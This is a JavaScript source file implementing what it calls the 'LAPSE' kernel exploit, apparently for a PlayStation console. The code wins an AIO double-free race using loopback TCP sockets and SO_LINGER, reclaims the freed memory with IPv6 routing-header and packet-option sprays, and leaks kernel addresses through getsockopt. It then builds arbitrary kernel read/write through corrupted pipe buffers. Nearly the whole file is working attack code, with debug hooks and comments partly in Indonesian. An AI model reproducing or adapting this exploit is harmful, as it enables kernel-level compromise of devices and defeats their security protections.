//#region Variables
const NUM_REQS = 3; // 0x80 kmalloc zone since SceKernelAioRWRequest.sizeof * 3 = 0x78
const NUM_WORKER = 2;
const NUM_SPRAY = 0x200;
const NUM_ATTEMPT = 0x80;
const NUM_HANDLES = 0x100;
const NUM_IPV6_SOCK = 0x80;
const NUM_SPRAY_SOCK = 0x20;
//#endregion
//#region Contants
const SCE_KERNEL_ERROR_ESRCH = 0x80020003;

const AIO_OP_CANCEL = 1;
const AIO_OP_WAIT = 2;
const AIO_OP_POLL = 4;
const AIO_OP_DELETE = 8;

const AIO_MAX_NUM = 0x80;
const AIO_WAIT_AND = 1;
const AIO_CMD_READ = 1;
const AIO_CMD_WRITE = 2;
const AIO_CMD_MULTI = 0x1000;
const AIO_PRIORITY_HIGH = 3;
const AIO_STATE_COMPLETE = 3;
const AIO_STATE_ABORTED = 4;

const block_ss = new Array(2);
const rthdr_twins = new Array(2);
const pktopts_twins = new Array(2);
const ipv6_socks = new Array(NUM_IPV6_SOCK);
const spray_socks = new Array(NUM_SPRAY_SOCK);
const spray_ids = new Uint32Array(NUM_SPRAY);
const block_ids = new Uint32Array(NUM_WORKER);
const outs = new Uint32Array(AIO_MAX_NUM);

let race_worker = undefined;

let evf = undefined;
let reqs1 = undefined;
let reqs1_addr = undefined;
let evf_cv_addr = undefined;
let aio_info_addr = undefined;
let target_id = undefined;

fn.accept = new NativeFunction(0x1e, 'number');
fn.getsockname = new NativeFunction(0x20, 'number');
fn.connect = new NativeFunction(0x62, 'number');
fn.bind = new NativeFunction(0x68, 'number');
fn.listen = new NativeFunction(0x6a, 'number');
fn.evf_create = new NativeFunction(0x21a, 'number');
fn.evf_delete = new NativeFunction(0x21b, 'number');
fn.evf_set = new NativeFunction(0x220, 'number');
fn.evf_clear = new NativeFunction(0x221, 'number');
fn.aio_multi_delete = new NativeFunction(0x296, 'number');
fn.aio_multi_wait = new NativeFunction(0x297, 'number');
fn.aio_multi_poll = new NativeFunction(0x298, 'number');
fn.aio_multi_cancel = new NativeFunction(0x29a, 'number');
fn.aio_submit_cmd = new NativeFunction(0x29d, 'number');
//#endregion
//#region Functions
function build_reqs1(count, fd = -1) {
  mem.bset(reqs1.addr, SceKernelAioRWRequest.sizeof * AIO_MAX_NUM);
  for (let i = 0; i < count; i++) {
    reqs1[i].nbyte = fd === -1 ? 0 : 1;
    reqs1[i].fd = fd;
  }
}

function spray_aio(cmd, num_reqs, ids, count = ids.length) {
  const step = cmd & AIO_CMD_MULTI ? num_reqs : 1;
  count = cmd & AIO_CMD_MULTI ? count / step : count;

  const ids_addr = ids.buffer.data();
  const total = count * step;

  for (let i = 0; i < total; i += step) {
    const ids_offset_addr = ids_addr.add(i * Uint32Array.BYTES_PER_ELEMENT);

    fn.aio_submit_cmd.invoke(cmd, reqs1.addr, num_reqs, AIO_PRIORITY_HIGH, ids_offset_addr);
  }
}

function process_aio(op, ids, offset = 0, count = ids.length - offset) {
  const ids_addr = ids.buffer.data();
  const outs_addr = outs.buffer.data();

  while (count > 0) {
    const step = Math.min(count, AIO_MAX_NUM);

    const ids_offset_addr = ids_addr.add(offset * Uint32Array.BYTES_PER_ELEMENT);

    if (op & AIO_OP_CANCEL) {
      fn.aio_multi_cancel.invoke(ids_offset_addr, step, outs_addr);
    }

    if (op & AIO_OP_WAIT) {
      fn.aio_multi_wait.invoke(ids_offset_addr, step, outs_addr, AIO_WAIT_AND, 0);
    }

    if (op & AIO_OP_POLL) {
      fn.aio_multi_poll.invoke(ids_offset_addr, step, outs_addr);
    }

    if (op & AIO_OP_DELETE) {
      logger.debug(`[aio] delete offset=${offset} count=${step}`);
      fn.aio_multi_delete.invoke(ids_offset_addr, step, outs_addr);
    }

    count -= step;
    offset += step;
  }
}

async function double_free_reqs2() {
  const which_req = NUM_REQS - 1;
  const aio_ids = new Uint32Array(NUM_REQS);

  // Indeks eksplisit untuk memisahkan status poll main thread dari status
  // delete yang ditulis race worker.
  const OUTS_MAIN_INDEX = 0;
  const OUTS_WORKER_INDEX = 1;

  build_reqs1(NUM_REQS);

  const aio_ids_offset_addr = aio_ids.buffer.data().add(which_req * Uint32Array.BYTES_PER_ELEMENT);
  const outs_offset_addr = outs.buffer.data().add(1 * Uint32Array.BYTES_PER_ELEMENT);

  await spawn_race_worker(aio_ids_offset_addr, outs_offset_addr);

  const server_addr = sockaddr_in.new();
  server_addr.sin_family = AF_INET;
  server_addr.sin_port = 0x8d13; // 5005
  server_addr.sin_addr = 0x0100007f; // 127.0.0.1

  const server_sock = make_socket(AF_INET, SOCK_STREAM);
  logger.debug(`server_sock: ${server_sock}`);

  const optval_addr = mem.alloc(4);
  arw.view(optval_addr).setInt32(0, 1, true);

  if (fn.setsockopt.invoke(server_sock, SOL_SOCKET, SO_REUSEADDR, optval_addr, 4) === -1) {
    throw new SyscallError(`Unable to set socket option for fd ${server_sock} !!`);
  }

  mem.free(optval_addr);

  if (fn.bind.invoke(server_sock, server_addr.addr, sockaddr_in.sizeof) === -1) {
    throw new SyscallError(`Unable to bind socket ${server_sock} !!`);
  }

  if (fn.listen.invoke(server_sock, 1) === -1) {
    throw new SyscallError(`Unable to listen socket ${server_sock} !!`);
  }

  const client_linger = linger.new();
  client_linger.l_onoff = 1;
  client_linger.l_linger = 1;

  let won_race = false;
  const max_attempts = typeof diag !== 'undefined' ? diag.attempts(NUM_ATTEMPT) : NUM_ATTEMPT;

  if (typeof diag !== 'undefined') {
    diag.checkpoint('RACE_ATTEMPT', `double_free_reqs2 attempts=${max_attempts}`);
  }

  for (let i = 0; i < max_attempts; i++) {
    logger.debug('Attempt AIO double free race...');

    const client_sock = make_socket(AF_INET, SOCK_STREAM);
    logger.debug(`client_sock: ${client_sock}`);

    if (fn.connect.invoke(client_sock, server_addr.addr, sockaddr_in.sizeof) === -1) {
      throw new SyscallError(`Unable to connect socket ${client_sock} !!`);
    }

    const connected_sock = fn.accept.invoke(server_sock, 0, 0);
    logger.debug(`connected_sock: ${connected_sock}`);
    if (connected_sock === -1) {
      throw new SyscallError(`Unable to accept socket ${server_sock} !!`);
    }

    // force soclose() to sleep
    if (fn.setsockopt.invoke(client_sock, SOL_SOCKET, SO_LINGER, client_linger.addr, linger.sizeof) === -1) {
      throw new SyscallError(`Unable to set socket option for fd ${client_sock} !!`);
    }

    reqs1[which_req].fd = client_sock;

    spray_aio(AIO_CMD_READ | AIO_CMD_MULTI, NUM_REQS, aio_ids);
    process_aio(AIO_OP_CANCEL | AIO_OP_POLL, aio_ids);

    logger.debug(`aio_ids: ${aio_ids.hex()}`);

    // drop the reference so that aio_multi_delete() will trigger _fdrop()
    if (fn.close.invoke(client_sock) === -1) {
      throw new SyscallError(`Unable to close fd ${client_sock} !!`);
    }

    // Bersihkan status sebelum worker/poll agar attempt sebelumnya tidak
    // terbaca sebagai bukti kemenangan race pada attempt ini.
    outs.fill(0);

    const race_task = race_worker.execute('aio_delete');

    if (fn.sched_yield.invoke() === -1) {
      throw new SyscallError('Unable to yield scheduler !!');
    }

    process_aio(AIO_OP_POLL, aio_ids, which_req);

    const pollErr = outs[OUTS_MAIN_INDEX];
    logger.debug(`poll_err: ${pollErr.hex()}`);

    const info_addr = mem.alloc(TCP_INFO_SIZE);

    const info_size_addr = mem.alloc(4);
    arw.view(info_size_addr).setInt32(0, TCP_INFO_SIZE, true);

    if (fn.getsockopt.invoke(connected_sock, IPPROTO_TCP, TCP_INFO, info_addr, info_size_addr) === -1) {
      throw new SyscallError(`Unable to get socket option for fd ${connected_sock} !!`);
    }

    const tcp_state = arw.view(info_addr).getInt8(0);
    logger.debug(`tcp_state: ${tcp_state}`);

    mem.free(info_addr);
    mem.free(info_size_addr);

    // T-201/T-202: keputusan race memakai status index eksplisit + identitas req.
    const reqId = aio_ids[which_req];
    const reqGen = i;
    const observed = pollErr !== SCE_KERNEL_ERROR_ESRCH && tcp_state !== TCPS_ESTABLISHED;

    const reqKey = `aio:${reqId}`;

    if (typeof diag !== 'undefined' && Number.isFinite(reqId) && reqId > 0) {
      diag.registry.register(reqKey, 'aio_req', 'race');
    }

    if (typeof diag !== 'undefined') {
      diag.race({
        attempt: i,
        total: max_attempts,
        outs: pollErr,
        tcp_state,
        won: observed,
        verified: 'pending',
        req_id: reqId,
        gen: reqGen,
        phase: 'detect',
        delete_called: false,
      });
    }

    await race_task;

    let verifiedWin = false;

    if (observed) {
      const raceErrs = outs.slice(0, OUTS_WORKER_INDEX + 1);
      logger.debug(`race_errs: ${raceErrs.hex()}`);

      // if the code has no bugs then this isn't possible but we keep the
      // check for easier debugging
      if (raceErrs.every((v) => v === 0)) {
        logger.info('Looking for rthdr twins...');

        try {
          // RESTORE: double freed memory has been reclaimed with harmless data
          // PANIC: 0x80 malloc zone pointers aliased
          find_rthdr_twins();
        } catch (e) {
          const reason = `race-verify-exception:${e.message}`;
          logger.error(`AIO double free verification failed !! ${reason}`);

          if (typeof diag !== 'undefined') {
            diag.race({
              attempt: i,
              total: max_attempts,
              outs: pollErr,
              tcp_state,
              won: observed,
              verified: false,
              req_id: reqId,
              gen: reqGen,
              phase: 'verify-exception',
              reason,
              delete_called: false,
            });

            diag.taint(reqKey, reason);
            diag.taint(client_sock, reason);
            diag.taint(connected_sock, reason);
          }

          throw new Error(`AIO double free verification failed !! ${reason}`);
        }

        logger.info(`Found rthdr twins: ${rthdr_twins} !!`);

        logger.debug(`AIO double free achieved after ${i} iterations !!`);

        logger.info('AIO double free achieved !!');

        verifiedWin = true;
      } else {
        // T-204: verifikasi gagal setelah race terlihat menang. Jangan
        // jalankan AIO_OP_DELETE; tandai resource terkait agar cleanup juga
        // tidak menutupnya, lalu keluar dengan error terkontrol.
        const reason = `race-verify-failed:${raceErrs.hex()}`;
        logger.error(`AIO double free verification failed !! ${reason}`);

        if (typeof diag !== 'undefined') {
          diag.race({
            attempt: i,
            total: max_attempts,
            outs: pollErr,
            tcp_state,
            won: observed,
            verified: false,
            req_id: reqId,
            gen: reqGen,
            phase: 'verify-fail',
            reason,
            delete_called: false,
          });

          diag.taint(reqKey, reason);
          diag.taint(client_sock, reason);
          diag.taint(connected_sock, reason);
        }

        throw new Error(`AIO double free verification failed !! ${reason}`);
      }
    }

    if (verifiedWin) {
      // T-203: AIO_OP_DELETE hanya dijalankan di fase commit, setelah
      // verifikasi race berhasil.
      process_aio(AIO_OP_DELETE, aio_ids, which_req);

      // MEMLEAK: if we won the race, aio_obj.ao_num_reqs got decremented
      // twice. this will leave one request undeleted
      process_aio(AIO_OP_DELETE, aio_ids);

      won_race = true;
    }

    if (typeof diag !== 'undefined') {
      diag.race({
        attempt: i,
        total: max_attempts,
        outs: pollErr,
        tcp_state,
        won: observed,
        verified: verifiedWin,
        req_id: reqId,
        gen: reqGen,
        phase: verifiedWin ? 'commit' : observed ? 'verify-fail' : 'skip',
        reason: verifiedWin ? 'verified' : observed ? 'not-confirmed' : 'not-observed',
        delete_called: verifiedWin,
      });

      if (won_race) {
        diag.checkpoint('RACE_WON', `attempt=${i + 1}`);
      }
    }

    if (fn.close.invoke(connected_sock) === -1) {
      throw new SyscallError(`Unable to close fd ${connected_sock} !!`);
    }

    if (won_race) break;
  }

  stop_race_worker();

  if (fn.close.invoke(server_sock) === -1) {
    throw new SyscallError(`Unable to close fd ${server_sock} !!`);
  }

  mem.free(server_addr.addr);
  mem.free(client_linger.addr);

  if (!won_race) {
    throw new Error('AIO double free failed !!');
  }
}

function make_karw() {
  logger.info('Initiate kernel ARW...');

  spray_rthdr0_len = build_rthdr(spray_rthdr0_addr, 0x100);

  const ip6po_pktinfo_addr = reqs1_addr.add(0x10);
  logger.debug(`ip6po_pktinfo_addr: ${ip6po_pktinfo_addr}`);

  arw.view(spray_rthdr0_addr).setBInt(0x10, ip6po_pktinfo_addr, true); // pktopts.ip6po_pktinfo = &pktopts.ip6po_pktinfo

  logger.info(`Overwrite ${pktopts_twins[0]} pktopts started...`);

  if (fn.close.invoke(pktopts_twins[1]) === -1) {
    throw new SyscallError(`Unable to close fd ${pktopts_twins[1]} !!`);
  }

  pktopts_twins[1] = 0;

  const tclass_addr = mem.alloc(4);
  const tclass_len_addr = mem.alloc(4);

  let overwritten = false;
  for (let i = 0; i < NUM_ATTEMPT; i++) {
    for (let i = 0; i < ipv6_socks.length; i++) {
      // if a socket doesn't have a pktopts, setting the rthdr will make
      // one. the new pktopts might reuse the memory instead of the
      // rthdr. make sure the sockets already have a pktopts before
      const marker = (i << 0x10) | 0x1337;
      arw.view(spray_rthdr0_addr).setUint32(k_ip6po_tclass, marker, true);
      set_rthdr(ipv6_socks[i]);
    }

    arw.view(tclass_len_addr).setInt32(0, 4, true);
    if (fn.getsockopt.invoke(pktopts_twins[0], IPPROTO_IPV6, IPV6_TCLASS, tclass_addr, tclass_len_addr) === -1) {
      throw new SyscallError(`Unable to get socket option for fd ${pktopts_twins[0]} !!`);
    }

    const marker = arw.view(tclass_addr).getUint32(0, true);
    const tag = marker & 0xffff;
    const idx = marker >>> 0x10;
    if (tag === 0x1337) {
      pktopts_twins[1] = ipv6_socks[idx];
      logger.debug(`reclaim_sock: ${pktopts_twins[1]}`);

      ipv6_socks.splice(idx, 1);

      overwritten = true;

      logger.debug(`Overwritten ${pktopts_twins[0]} pktopts after ${i} iterations !!`);

      break;
    }
  }

  mem.free(tclass_addr);
  mem.free(tclass_len_addr);

  if (!overwritten) {
    throw new Error(`Unable to overwite ${pktopts_twins[0]} pktopts !!`);
  }

  logger.info(`Overwritten ${pktopts_twins[0]} pktopts !!`);

  const pktinfo_addr = mem.alloc(0x14);
  const nhop_addr = mem.alloc(4);
  const buf_addr = mem.alloc(8);

  function kread8(addr) {
    if (addr.eq(0)) {
      throw new Error('Empty addr !!');
    }

    arw.view(pktinfo_addr).setBInt(0, ip6po_pktinfo_addr, true); // pktopts.ip6po_pktinfo = &pktopts.ip6po_pktinfo

    let offset = 0;
    while (offset < 8) {
      arw.view(pktinfo_addr).setBInt(8, addr.add(offset), true); // pktopts.ip6po_nexthop = addr + offset

      if (fn.setsockopt.invoke(pktopts_twins[0], IPPROTO_IPV6, IPV6_PKTINFO, pktinfo_addr, 0x14) === -1) {
        throw new SyscallError(`Unable to set socket option for fd ${pktopts_twins[0]} !!`);
      }

      arw.view(nhop_addr).setInt32(0, 8 - offset, true);

      if (fn.getsockopt.invoke(pktopts_twins[0], IPPROTO_IPV6, IPV6_NEXTHOP, buf_addr.add(offset), nhop_addr) === -1) {
        throw new SyscallError(`Unable to get socket option for fd ${pktopts_twins[0]} !!`);
      }

      const n = arw.view(nhop_addr).getInt32(0, true);
      if (n === 0) {
        arw.view(buf_addr).setUint8(offset, 0);
        offset += 1;
      } else {
        offset += n;
      }
    }

    return arw.view(buf_addr).getBInt(0, true);
  }

  kread8(evf_cv_addr);
  const kstr = String.from(buf_addr);
  logger.debug(`kstr: ${kstr}`);

  if (kstr !== 'evf cv') {
    throw new Error(`Expected 'evf cv' got ${kstr} !!`);
  }

  if (version.console === 4) {
    kernel_base = evf_cv_addr.sub(impl.k_evf_cv_desc);
    logger.info(`kernel base: ${kernel_base}`);

    if (typeof diag !== 'undefined') {
      diag.validate_pointer('evf_cv_addr', evf_cv_addr);
      diag.validate_kernel_base('kernel_base', kernel_base);
    }
  }

  const p = kread8(aio_info_addr.add(8));
  logger.debug(`proc: ${p}`);

  const mask = new BInt('0xffff000000000000');
  if (p.and(mask).neq(mask)) {
    throw new Error(`${p} is not valid kernel address !!`);
  }

  const p_pid = kread8(p.add(k_proc_pid));
  logger.debug(`p_pid: ${p_pid.i}`);

  const pid = fn.getpid.invoke();
  logger.debug(`pid: ${pid}`);

  if (pid !== Number(p_pid)) {
    throw new Error(`Expected pid ${pid} got ${p_pid} !!`);
  }

  const p_fd = kread8(p.add(0x48));
  logger.debug(`p_fd: ${p_fd}`);

  fdt_ofiles = kread8(p_fd).add(k_filedesc_fdt_ofiles);
  logger.debug(`fdt_ofiles: ${fdt_ofiles}`);

  const master_pipe_fp = kread8(fdt_ofiles.add(master_pipe[0] * k_filedesc_sizeof));
  logger.debug(`master_pipe_fp: ${master_pipe_fp}`);

  const victim_pipe_fp = kread8(fdt_ofiles.add(victim_pipe[0] * k_filedesc_sizeof));
  logger.debug(`victim_pipe_fp: ${victim_pipe_fp}`);

  const master_pipe_f_data = kread8(master_pipe_fp);
  logger.debug(`master_pipe_f_data: ${master_pipe_f_data}`);

  const victim_pipe_f_data = kread8(victim_pipe_fp);
  logger.debug(`victim_pipe_f_data: ${victim_pipe_f_data}`);

  if (typeof diag !== 'undefined') {
    diag.validate_pointer('p_fd', p_fd);
    diag.validate_pointer('fdt_ofiles', fdt_ofiles);
    diag.validate_pointer('master_pipe_fp', master_pipe_fp);
    diag.validate_pointer('victim_pipe_fp', victim_pipe_fp);
    diag.validate_pointer('master_pipe_f_data', master_pipe_f_data);
    diag.validate_pointer('victim_pipe_f_data', victim_pipe_f_data);
  }

  mem.bset(pktinfo_addr, 0x14);

  arw.view(pktinfo_addr).setBInt(0, master_pipe_f_data.add(8), true); // pktopts.ip6po_pktinfo = &((pipe *)master_pipe_fp->f_data)->pipe_buffer.out
  arw.view(pktinfo_addr).setBInt(8, 0, true); // pktopts.ip6po_nexthop = 0

  if (fn.setsockopt.invoke(pktopts_twins[0], IPPROTO_IPV6, IPV6_PKTINFO, pktinfo_addr, 0x14) === -1) {
    throw new SyscallError(`Unable to set socket option for fd ${pktopts_twins[0]} !!`);
  }

  arw.view(pktinfo_addr).setUint32(0, 0, true); // pipebuf.out
  arw.view(pktinfo_addr).setUint32(4, PAGE_SIZE, true); // pipebuf.size
  arw.view(pktinfo_addr).setBInt(8, victim_pipe_f_data, true); // pipebuf.buffer

  if (fn.setsockopt.invoke(pktopts_twins[0], IPPROTO_IPV6, IPV6_PKTINFO, pktinfo_addr, 0x14) === -1) {
    throw new SyscallError(`Unable to set socket option for fd ${pktopts_twins[0]} !!`);
  }

  kv = new KernelView(master_pipe, victim_pipe);

  inc_karw_pipe_refcnt();

  logger.info('Achieved kernel ARW !!');

  if (typeof diag !== 'undefined') {
    diag.log_kv(kv);
    diag.checkpoint('KARW', 'kv ready');
  }
}
async function exploit_main() {
  logger.info('===LAPSE===');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('INIT', 'lapse exploit start');
  }

  try {
    init();
    setup();
    await double_free_reqs2();
    leak_kaddrs();
    double_free_reqs1();
    make_karw();

    logger.info('Corrupted context cleanup started...');

    // Remove pktinfo pointers
    remove_pktinfo_from_so(pktopts_twins[0]);

    // Remove rthdr pointers
    remove_rthdr_from_so(pktopts_twins[1]);
    remove_rthdr_from_so(rthdr_twins[0]);

    logger.info('Corrupted context cleanup completed !!');
  } finally {
    try {
      cleanup();
    } catch (cleanup_err) {
      logger.error(`Unable to cleanup: ${cleanup_err}`);
    }
  }

  logger.info('===END===');
}
//#endregion
//#region Structs
const linger = new Struct('linger', [
  { type: 'Int32', name: 'l_onoff' },
  { type: 'Int32', name: 'l_linger' },
]);

const SceKernelAioResult = new Struct('SceKernelAioResult', [
  { type: 'Int64', name: 'return_value' },
  { type: 'Int32', name: 'state' },
  { type: 'Uint32', name: '_pad' },
]);

const SceKernelAioRWRequest = new Struct('SceKernelAioRWRequest', [
  { type: 'Uint64', name: 'offset' },
  { type: 'Uint64', name: 'nbyte' },
  { type: 'Uint64', name: 'buf' },
  { type: 'SceKernelAioResult*', name: 'result' },
  { type: 'Int32', name: 'fd' },
]);

const aio_entry = new Struct('aio_entry', [
  { type: 'Uint32', name: 'ar2_cmd' },
  { type: 'Uint32', name: 'ar2_ticket' },
  { type: 'Uint8', name: '_unk1', count: 8 },
  { type: 'Uint64', name: 'ar2_reqs1' },
  { type: 'Uint64', name: 'ar2_info' },
  { type: 'Uint64', name: 'ar2_batch' },
  { type: 'Uint64', name: 'ar2_spinfo' },
  { type: 'SceKernelAioResult', name: 'ar2_result' },
  { type: 'Uint64', name: 'ar2_file' },
  { type: 'Uint64', name: '_unk2' },
  { type: 'Uint64', name: 'ar2_qentry' },
  { type: 'Uint8', name: '_pad2', count: 0x28 },
]);

const aio_batch = new Struct('aio_batch', [
  { type: 'Uint32', name: 'ar3_num_reqs' },
  { type: 'Uint32', name: 'ar3_reqs_left' },
  { type: 'Uint32', name: 'ar3_state' },
  { type: 'Uint32', name: 'ar3_done' },
  { type: 'Uint8', name: '_unk1', count: 0x18 },
  { type: 'Uint32', name: 'lock_object_flags' },
  { type: 'Uint8', name: '_unk2', count: 0x0c },
  { type: 'Uint64', name: 'lock_object_lock' },
  { type: 'Uint8', name: '_unk3', count: 0x10 },
  { type: 'Uint64', name: 'ar3_waiter' },
  { type: 'Uint8', name: '_pad2', count: 0x28 },
]);
//#endregion
